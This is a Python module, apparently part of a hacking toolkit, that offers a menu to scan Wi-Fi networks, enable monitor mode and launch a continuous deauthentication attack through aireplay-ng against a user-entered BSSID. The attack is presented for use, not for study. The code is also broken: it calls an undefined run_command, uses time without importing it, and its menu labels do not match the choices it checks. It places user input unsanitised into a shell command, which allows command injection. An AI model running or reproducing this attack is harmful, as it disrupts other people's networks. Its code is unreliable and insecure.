
# modules/wifi_auditor.py
import os
import subprocess
from colorama import Fore, Style, init

init(autoreset=True)

class WifiAuditor:
    def __init__(self):
        self.interface = "wlan0" # Default, change if needed

    def show_banner(self):
        print(f"\n{Fore.YELLOW}--- WiFi Auditor ---{Style.RESET_ALL}")

    def scan_networks(self):
        self.show_banner()
        print(f"{Fore.CYAN}[*] Scanning for nearby networks...{Style.RESET_ALL}")
        # Using 'iwlist' as a simple example. 'airodump-ng' is better but needs monitor mode.
        run_command(f"iwlist {self.interface} scan | grep ESSID")

    def start_monitor_mode(self):
        self.show_banner()
        print(f"{Fore.CYAN}[*] Attempting to enable monitor mode on {self.interface}...{Style.RESET_ALL}")
        # This requires airmon-ng and root
        run_command(f"airmon-ng start {self.interface}")
        print(f"{Fore.YELLOW}[-] Note: Your interface name might have changed to something like 'wlan0mon'.{Style.RESET_ALL}")
        input("Press Enter to continue...")

    def deauth_attack(self):
        self.show_banner()
        target_bssid = input(f"{Fore.BLUE}[?]{Style.RESET_ALL} Enter Target BSSID: ")
        print(f"{Fore.RED}[!] Starting continuous deauthentication attack. Press Ctrl+C to stop.{Style.RESET_ALL}")
        # This requires aireplay-ng and monitor mode
        run_command(f"aireplay-ng --deauth 0 -a {target_bssid} wlan0mon") # Assuming interface is wlan0mon

    def run_menu(self):
        while True:
            menu = f"""
{Fore.GREEN}[01]{Style.RESET_ALL} Scan Networks
{Fore.GREEN}[02]{Style.RESET_ALL} Start Monitor Mode (Requires Root & airmon-ng)
{Fore.GREEN}[03]{Style.RESET_ALL} Deauth Attack (Requires Root & aireplay-ng)
{Fore.GREEN}[00]{Style.RESET_ALL} Back to Main Menu
            """
            print(menu)
            choice = input(f"{Fore.BLUE}[?]{Style.RESET_ALL} Select an option: ")

            if choice == '1':
                self.scan_networks()
            elif choice == '2':
                self.start_monitor_mode()
            elif choice == '3':
                self.deauth_attack()
            elif choice == '0':
                break
            else:
                print(f"{Fore.RED}[!] Invalid option.{Style.RESET_ALL}")
                time.sleep(1)
